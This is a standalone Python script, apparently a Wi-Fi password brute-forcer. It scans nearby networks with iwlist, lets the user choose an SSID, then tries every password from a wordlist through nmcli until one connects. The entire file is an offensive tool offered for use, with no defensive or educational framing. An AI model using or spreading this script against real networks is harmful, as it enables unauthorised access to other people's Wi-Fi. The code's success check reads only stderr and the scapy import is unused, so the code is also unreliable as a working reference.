import os
import subprocess
from scapy.all import *

# Default wordlist path
DEFAULT_WORDLIST = "default_wordlist.txt"

def scan_wifi():
    """Scan for available Wi-Fi networks."""
    print("[+] Scanning for Wi-Fi networks...")
    networks = []
    try:
        # Run iwlist scan to get nearby networks
        result = subprocess.run(["iwlist", "wlan0", "scan"], capture_output=True, text=True)
        lines = result.stdout.split("\n")
        
        for line in lines:
            if "ESSID:" in line:
                ssid = line.split("ESSID:")[1].strip().strip('"')
                networks.append(ssid)
    
    except Exception as e:
        print(f"[!] Error scanning networks: {e}")
    
    return networks

def select_network(networks):
    """Select a network from the list."""
    if not networks:
        print("[!] No networks found.")
        return None
    
    print("\nAvailable networks:")
    for i, net in enumerate(networks):
        print(f"{i+1}. {net}")
    
    while True:
        try:
            choice = int(input("Select network (1-{}): ".format(len(networks))))
            if 1 <= choice <= len(networks):
                return networks[choice-1]
            else:
                print("[!] Invalid selection.")
        except ValueError:
            print("[!] Please enter a number.")

def connect_to_wifi(ssid, password):
    """Connect to a Wi-Fi network using the given password."""
    print(f"[*] Attempting to connect to {ssid} with password '{password}'...")
    try:
        # Use nmcli to connect (Linux)
        cmd = ["nmcli", "device", "wifi", "connect", ssid, "password", password]
        result = subprocess.run(cmd, capture_output=True, text=True)
        if "successfully" in result.stderr.lower():
            print("[+] Connected successfully!")
            return True
        else:
            print("[!] Connection failed.")
            return False
    except Exception as e:
        print(f"[!] Error connecting: {e}")
        return False

def main():
    # Scan for networks
    networks = scan_wifi()
    if not networks:
        return
    
    # Select network
    selected_ssid = select_network(networks)
    if not selected_ssid:
        return
    
    # Check for wordlist
    wordlist_path = input("Enter wordlist path (or press Enter for default): ")
    if not wordlist_path:
        wordlist_path = DEFAULT_WORDLIST
    
    if not os.path.exists(wordlist_path):
        print(f"[!] Wordlist not found at {wordlist_path}")
        return
    
    # Try each password
    with open(wordlist_path, 'r') as f:
        passwords = [line.strip() for line in f.readlines()]
    
    for pwd in passwords:
        if connect_to_wifi(selected_ssid, pwd):
            break

if __name__ == "__main__":
    main()
